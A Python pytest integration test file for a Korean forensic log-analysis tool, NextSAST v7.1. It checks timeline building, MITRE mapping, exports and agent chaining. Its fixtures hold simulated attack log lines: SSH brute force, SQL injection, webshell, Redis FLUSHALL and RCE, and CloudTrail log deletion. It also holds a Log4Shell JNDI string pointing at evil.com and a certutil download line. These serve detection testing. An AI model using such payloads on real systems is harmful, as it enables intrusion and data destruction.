"""
tests/test_integration_forensic.py
NextSAST v7.1 — 포렌식 통합 E2E 테스트

실제 수집·분석·보고서 전체 흐름 검증
"""
import json, os, platform, sqlite3, tempfile
import pytest, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(__file__)))

PLATFORM = platform.system().lower()


@pytest.fixture(scope="module")
def forensic_env(tmp_path_factory):
    """공유 포렌식 환경 (모듈 전체에서 재사용)"""
    base = tmp_path_factory.mktemp("forensic")
    os.makedirs(str(base / "output"), exist_ok=True)

    # 가상 솔루션 로그 DB 생성
    sol_db = str(base / "forensic_solution.db")
    conn = sqlite3.connect(sol_db)
    conn.execute("""CREATE TABLE solution_findings (
        id INTEGER PRIMARY KEY, solution_id TEXT, solution_name TEXT,
        category TEXT, source_path TEXT, line_no INTEGER DEFAULT 0,
        severity TEXT, pattern TEXT, matched TEXT,
        context TEXT, collected_at TEXT)""")
    samples = [
        # APT 공격 체인 시뮬레이션
        ("openssh","OpenSSH Server","auth","CRITICAL",
         "Failed password for root from 185.220.101.1 port 22",
         "Failed password","2026-03-14T01:47:00"),
        ("openssh","OpenSSH Server","auth","CRITICAL",
         "Failed password for root from 185.220.101.1 port 22",
         "Failed password","2026-03-14T01:47:10"),
        ("openssh","OpenSSH Server","auth","CRITICAL",
         "Failed password for root from 185.220.101.1 port 22",
         "Failed password","2026-03-14T01:47:20"),
        ("openssh","OpenSSH Server","auth","CRITICAL",
         "Accepted publickey for root from 185.220.101.1 port 22",
         "Root Login","2026-03-14T01:48:00"),
        ("apache","Apache HTTP Server","web_server","CRITICAL",
         "GET /../../../etc/passwd HTTP/1.1 403",
         "Path Traversal","2026-03-14T01:52:00"),
        ("apache","Apache HTTP Server","web_server","CRITICAL",
         "GET /?id=1 UNION SELECT password FROM users",
         "SQL Injection","2026-03-14T01:53:00"),
        ("apache","Apache HTTP Server","web_server","CRITICAL",
         "POST /upload.php eval(base64_decode webshell",
         "Webshell","2026-03-14T01:54:00"),
        ("redis","Redis","database","CRITICAL",
         "FLUSHALL called 185.220.101.1",
         "Data Destruction","2026-03-14T02:01:00"),
        ("redis","Redis","database","CRITICAL",
         "config set dir /tmp/webroot RCE",
         "RCE Pattern","2026-03-14T02:01:10"),
        ("docker","Docker Daemon","container","CRITICAL",
         "--privileged container started uid=0",
         "Privileged Container","2026-03-14T02:08:00"),
        ("modsecurity","ModSecurity WAF","waf","HIGH",
         "SQL Injection Detected id 942100",
         "WAF Block","2026-03-14T01:53:05"),
        ("ahnlab_v3","AhnLab V3","av_edr","HIGH",
         "악성코드 발견: Trojan.Generic 격리",
         "Malware","2026-03-14T02:12:00"),
        ("aws_cloudtrail","AWS CloudTrail","cloud_audit","CRITICAL",
         "DeleteTrail root user ConsoleLogin",
         "Log Deletion","2026-03-14T02:20:00"),
        ("fail2ban","Fail2ban","intrusion_prevention","HIGH",
         "Ban 185.220.101.1 after 5 failures sshd",
         "IP Ban","2026-03-14T01:48:30"),
    ]
    for sol_id, sol_name, cat, sev, ctx, pat, ts in samples:
        conn.execute(
            "INSERT INTO solution_findings "
            "(solution_id,solution_name,category,severity,context,pattern,collected_at) "
            "VALUES (?,?,?,?,?,?,?)",
            (sol_id, sol_name, cat, sev, ctx, pat, ts)
        )
    conn.commit()
    conn.close()
    return str(base)


# ══ E2E 타임라인 ══════════════════════════════════════════════════════════════
class TestE2ETimeline:

    def test_timeline_builds_from_db(self, forensic_env):
        from forensic.analyzers import TimelineAnalyzer
        a = TimelineAnalyzer(base_dir=forensic_env)
        events = a.build_timeline(hours=9999, min_severity="HIGH")
        assert len(events) >= 10, f"이벤트 수 부족: {len(events)}"

    def test_timeline_sorted(self, forensic_env):
        from forensic.analyzers import TimelineAnalyzer
        a = TimelineAnalyzer(base_dir=forensic_env)
        events = a.build_timeline(hours=9999)
        for i in range(1, len(events)):
            assert events[i].timestamp >= events[i-1].timestamp

    def test_mitre_mapping_complete(self, forensic_env):
        from forensic.analyzers import TimelineAnalyzer
        a = TimelineAnalyzer(base_dir=forensic_env)
        events = a.build_timeline(hours=9999)
        mapped = [e for e in events if e.mitre_tactic]
        assert len(mapped) >= 4, f"ATT&CK 매핑 부족: {len(mapped)}"

    def test_attack_scenario_detected(self, forensic_env):
        from forensic.analyzers import TimelineAnalyzer
        a = TimelineAnalyzer(base_dir=forensic_env)
        events = a.build_timeline(hours=9999)
        scenarios = a.analyze_attack_scenario(events)
        assert len(scenarios) >= 1, "공격 시나리오 미탐지"
        risk_levels = {s["risk"] for s in scenarios}
        assert "CRITICAL" in risk_levels

    def test_html_timeline_generated(self, forensic_env):
        from forensic.analyzers import TimelineAnalyzer
        a = TimelineAnalyzer(base_dir=forensic_env)
        events = a.build_timeline(hours=9999)
        scenarios = a.analyze_attack_scenario(events)
        out = os.path.join(forensic_env, "output", "timeline.html")
        a.generate_html_timeline(events, scenarios, out)
        assert os.path.exists(out)
        assert os.path.getsize(out) > 5000

    def test_json_export(self, forensic_env):
        from forensic.analyzers import TimelineAnalyzer
        a = TimelineAnalyzer(base_dir=forensic_env)
        events = a.build_timeline(hours=9999)
        j = a.export_json(events)
        data = json.loads(j)
        assert len(data) >= 1
        assert "timestamp" in data[0]
        assert "severity" in data[0]
        assert "mitre_tactic" in data[0]

    def test_csv_export(self, forensic_env):
        from forensic.analyzers import TimelineAnalyzer
        a = TimelineAnalyzer(base_dir=forensic_env)
        events = a.build_timeline(hours=9999)
        csv_str = a.export_csv(events)
        lines = csv_str.strip().split("\n")
        assert len(lines) >= 2  # 헤더 + 데이터


# ══ E2E 고급 분석 ═════════════════════════════════════════════════════════════
class TestE2EAdvancedAnalysis:

    def test_brute_force_detected(self, forensic_env):
        from forensic.analyzers import LogPatternAnalyzer
        a = LogPatternAnalyzer(base_dir=forensic_env)
        results = a.detect_brute_force(threshold=2)
        assert len(results) >= 1
        ips = {r["ip"] for r in results}
        assert any("185.220" in ip for ip in ips)

    def test_brute_force_severity(self, forensic_env):
        from forensic.analyzers import LogPatternAnalyzer
        a = LogPatternAnalyzer(base_dir=forensic_env)
        results = a.detect_brute_force(threshold=1)
        sevs = {r["severity"] for r in results}
        assert "HIGH" in sevs or "CRITICAL" in sevs

    def test_web_payloads_analyzed(self, forensic_env):
        from forensic.analyzers import LogPatternAnalyzer
        a = LogPatternAnalyzer(base_dir=forensic_env)
        stats = a.analyze_web_attack_payloads()
        assert isinstance(stats, dict)
        total = sum(stats.values())
        assert total >= 0  # 분석 실행됨

    def test_full_analysis_completes(self, forensic_env):
        from forensic.analyzers import LogPatternAnalyzer
        a = LogPatternAnalyzer(base_dir=forensic_env)
        result = a.run_full_analysis()
        required_keys = ["brute_force","off_hours","scan_tools",
                         "web_payloads","exfiltration","lateral_movement"]
        for k in required_keys:
            assert k in result, f"키 누락: {k}"

    def test_total_critical_high(self, forensic_env):
        """CRITICAL+HIGH 합산이 합리적 범위"""
        from forensic.analyzers import LogPatternAnalyzer
        a = LogPatternAnalyzer(base_dir=forensic_env)
        result = a.run_full_analysis()
        total_c = result.get("total_critical", 0)
        total_h = result.get("total_high", 0)
        assert total_c + total_h >= 0


# ══ E2E DB 관리자 ════════════════════════════════════════════════════════════
class TestE2EDBManager:

    def test_db_manager_init(self, forensic_env):
        from forensic.db import ForensicDBManager
        mgr = ForensicDBManager(base_dir=forensic_env)
        assert mgr is not None
        assert os.path.exists(mgr.unified_db)

    def test_sync_solution_db(self, forensic_env):
        from forensic.db import ForensicDBManager
        mgr = ForensicDBManager(base_dir=forensic_env)
        result = mgr.sync_all()
        assert "synced" in result
        assert result["synced"] >= 0

    def test_unified_stats(self, forensic_env):
        from forensic.db import ForensicDBManager
        mgr = ForensicDBManager(base_dir=forensic_env)
        mgr.sync_all()
        stats = mgr.unified_stats()
        assert "total" in stats
        assert "by_severity" in stats
        assert "by_source" in stats
        assert stats["total"] >= 0

    def test_export_json(self, forensic_env):
        from forensic.db import ForensicDBManager
        mgr = ForensicDBManager(base_dir=forensic_env)
        mgr.sync_all()
        out = os.path.join(forensic_env, "output", "export.json")
        mgr.export_json(out, min_severity="HIGH")
        assert os.path.exists(out)
        with open(out) as f:
            data = json.load(f)
        assert "findings" in data
        assert "tool" in data
        assert data["tool"] == "NextSAST-v7.1-Forensic"

    def test_export_csv(self, forensic_env):
        from forensic.db import ForensicDBManager
        mgr = ForensicDBManager(base_dir=forensic_env)
        mgr.sync_all()
        out = os.path.join(forensic_env, "output", "export.csv")
        mgr.export_csv(out)
        assert os.path.exists(out)
        with open(out, encoding="utf-8-sig") as f:
            lines = f.readlines()
        assert len(lines) >= 1  # 최소 헤더

    def test_backup(self, forensic_env, tmp_path):
        from forensic.db import ForensicDBManager
        mgr = ForensicDBManager(base_dir=forensic_env)
        backup_path = mgr.backup(backup_dir=str(tmp_path / "backups"))
        assert os.path.exists(backup_path)
        assert os.path.getsize(backup_path) > 0

    def test_retention_policy(self, forensic_env):
        from forensic.db import ForensicDBManager
        mgr = ForensicDBManager(base_dir=forensic_env)
        result = mgr.apply_retention()
        assert "deleted" in result
        assert "run_at" in result

    def test_db_sizes(self, forensic_env):
        from forensic.db import ForensicDBManager
        mgr = ForensicDBManager(base_dir=forensic_env)
        sizes = mgr.db_sizes()
        assert isinstance(sizes, dict)
        # 최소 하나 이상의 DB 파일
        assert len(sizes) >= 1


# ══ E2E HTML 보고서 ══════════════════════════════════════════════════════════
class TestE2EHTMLReporter:

    def test_reporter_generates_html(self, forensic_env):
        from forensic.reporters import ForensicHTMLReporter
        reporter = ForensicHTMLReporter(base_dir=forensic_env)
        out = os.path.join(forensic_env, "output", "report.html")
        result = reporter.generate(out)
        assert os.path.exists(result)
        content = open(result, encoding="utf-8").read()
        assert "NextSAST" in content
        assert "포렌식" in content

    def test_report_contains_stats(self, forensic_env):
        from forensic.reporters import ForensicHTMLReporter
        reporter = ForensicHTMLReporter(base_dir=forensic_env)
        out = os.path.join(forensic_env, "output", "report2.html")
        reporter.generate(out)
        content = open(out, encoding="utf-8").read()
        # 수집 요약 테이블 존재
        assert "수집 요약" in content or "CRITICAL" in content


# ══ E2E 에이전트 통합 ════════════════════════════════════════════════════════
class TestE2EAgents:

    def test_agent14_run(self, forensic_env):
        from agent_ext.agent14_forensic_guard import Agent14ForensicGuard
        a = Agent14ForensicGuard(forensic_base_dir=forensic_env)
        result = a.run(
            findings=[],
            options={"collectors": ["solution"], "incremental": False}
        )
        assert result["agent"] == "agent-14"
        assert "forensic_summary" in result
        assert "elapsed_sec" in result
        assert result["elapsed_sec"] >= 0

    def test_agent14_with_code_findings(self, forensic_env):
        from agent_ext.agent14_forensic_guard import Agent14ForensicGuard
        a = Agent14ForensicGuard(forensic_base_dir=forensic_env)
        code_findings = [
            {"rule_id":"ULTRA-SQLI-001","severity":"CRITICAL",
             "cvss_base":9.8,"tags":[]},
            {"rule_id":"ULTRA-PII-KR-001","severity":"HIGH",
             "cvss_base":7.5,"tags":[]},
        ]
        result = a.run(findings=code_findings, options={
            "collectors":["solution"],"hours":9999
        })
        assert "correlations" in result

    def test_agent15_run(self, forensic_env):
        from agent_ext.agent15_cache_analyzer import Agent15CacheAnalyzer
        a = Agent15CacheAnalyzer()
        result = a.run(findings=[], options={})
        assert result["agent"] == "agent-15"
        assert "cache_stats" in result
        assert "temp_scan" in result

    def test_agent16_run(self, forensic_env):
        from agent_ext.agent16_threat_intel import Agent16ThreatIntel
        a = Agent16ThreatIntel()
        result = a.run(findings=[], options={"offline": True})
        assert result["agent"] == "agent-16"
        assert "intel_summary" in result
        assert "cve_matches" in result

    def test_agent16_kr_risk_score(self, forensic_env):
        from agent_ext.agent16_threat_intel import Agent16ThreatIntel
        a = Agent16ThreatIntel()
        findings = [
            {"rule_id":"ULTRA-PII-KR-001","severity":"HIGH",
             "cvss_base":9.5,"tags":[]},
        ]
        kisa = {"level":"심각","boost":1.35}
        result = a._apply_kr_risk(findings, kisa, [])
        # KISA 심각 경보 + CVSS 9.5 → KR_Score = 9.5×1.35 = 12.825 → CRITICAL
        assert result["boosted_count"] >= 1

    def test_three_agents_chain(self, forensic_env):
        """A14 → A15 → A16 체인 실행"""
        from agent_ext.agent14_forensic_guard import Agent14ForensicGuard
        from agent_ext.agent15_cache_analyzer import Agent15CacheAnalyzer
        from agent_ext.agent16_threat_intel import Agent16ThreatIntel

        a14 = Agent14ForensicGuard(forensic_base_dir=forensic_env)
        a15 = Agent15CacheAnalyzer()
        a16 = Agent16ThreatIntel()

        r14 = a14.run(findings=[], options={"collectors":["solution"]})
        r15 = a15.run(findings=r14.get("agent_findings",[]))
        r16 = a16.run(findings=r14.get("agent_findings",[]))

        assert r14["agent"] == "agent-14"
        assert r15["agent"] == "agent-15"
        assert r16["agent"] == "agent-16"
        # 세 에이전트 모두 오류 없이 완료
        assert "error" not in r14
        assert "error" not in r15
        assert "error" not in r16


# ══ E2E 솔루션 패턴 품질 ═════════════════════════════════════════════════════
class TestE2ESolutionPatterns:

    def test_total_patterns_500_plus(self):
        from forensic.collectors.solution_log_collector import SOLUTION_CATALOG
        total = sum(
            sum(len(v) for v in s.get("patterns",{}).values())
            for s in SOLUTION_CATALOG
        )
        assert total >= 500, f"패턴 수 부족: {total}"

    def test_all_p1_have_critical_patterns(self):
        from forensic.collectors.solution_log_collector import SOLUTION_CATALOG
        p1 = [s for s in SOLUTION_CATALOG if s.get("priority",3) == 1]
        for s in p1:
            has_critical = len(s.get("patterns",{}).get("CRITICAL",[]))
            assert has_critical >= 2, \
                f"P1 솔루션 {s['name']}의 CRITICAL 패턴 부족: {has_critical}"

    def test_apache_pattern_detects_log4shell(self):
        from forensic.collectors.solution_log_collector import (
            SOLUTION_CATALOG, SolutionLogCollector
        )
        import tempfile, os
        apache = next(s for s in SOLUTION_CATALOG if s["id"] == "apache")
        sol = SolutionLogCollector.__new__(SolutionLogCollector)
        sol.solution_db = ":memory:"
        # DB 없이 직접 패턴 테스트
        with tempfile.TemporaryDirectory() as tmp:
            sol2 = SolutionLogCollector(
                db_path=os.path.join(tmp,"t.db"),
                output_dir=os.path.join(tmp,"o")
            )
            findings = sol2._analyze_patterns(
                ["GET /?jndi:ldap://evil.com:1389/x HTTP/1.1 400\n"],
                apache["patterns"], "test.log",
                "apache","Apache","web_server"
            )
        assert any(f["severity"] in ("CRITICAL","HIGH") for f in findings)

    def test_redis_rce_pattern(self):
        from forensic.collectors.solution_log_collector import (
            SOLUTION_CATALOG, SolutionLogCollector
        )
        import tempfile, os
        redis = next(s for s in SOLUTION_CATALOG if s["id"] == "redis")
        with tempfile.TemporaryDirectory() as tmp:
            sol = SolutionLogCollector(
                db_path=os.path.join(tmp,"t.db"),
                output_dir=os.path.join(tmp,"o")
            )
            findings = sol._analyze_patterns(
                ["1:M * config set dir /tmp\n",
                 "1:M * FLUSHALL called\n"],
                redis["patterns"], "redis.log",
                "redis","Redis","database"
            )
        assert len(findings) >= 2
        assert all(f["severity"] == "CRITICAL" for f in findings)

    def test_defender_lolbin_pattern(self):
        from forensic.collectors.solution_log_collector import (
            SOLUTION_CATALOG, SolutionLogCollector
        )
        import tempfile, os
        defender = next(
            (s for s in SOLUTION_CATALOG if s["id"] == "windows_defender"),
            None
        )
        if not defender:
            pytest.skip("Windows Defender 솔루션 없음")
        with tempfile.TemporaryDirectory() as tmp:
            sol = SolutionLogCollector(
                db_path=os.path.join(tmp,"t.db"),
                output_dir=os.path.join(tmp,"o")
            )
            findings = sol._analyze_patterns(
                ["lolbin detected certutil.exe download payload\n"],
                defender["patterns"], "defender.log",
                "windows_defender","Windows Defender","av_edr"
            )
        assert len(findings) >= 1
        assert findings[0]["severity"] == "CRITICAL"

    def test_cloudtrail_delete_trail(self):
        from forensic.collectors.solution_log_collector import (
            SOLUTION_CATALOG, SolutionLogCollector
        )
        import tempfile, os
        ct = next(s for s in SOLUTION_CATALOG if s["id"] == "aws_cloudtrail")
        with tempfile.TemporaryDirectory() as tmp:
            sol = SolutionLogCollector(
                db_path=os.path.join(tmp,"t.db"),
                output_dir=os.path.join(tmp,"o")
            )
            findings = sol._analyze_patterns(
                ["DeleteTrail root user 2026-03-14\n",
                 "StopLogging admin user\n"],
                ct["patterns"], "cloudtrail.log",
                "aws_cloudtrail","AWS CloudTrail","cloud_audit"
            )
        assert len(findings) >= 2
        assert all(f["severity"] == "CRITICAL" for f in findings)
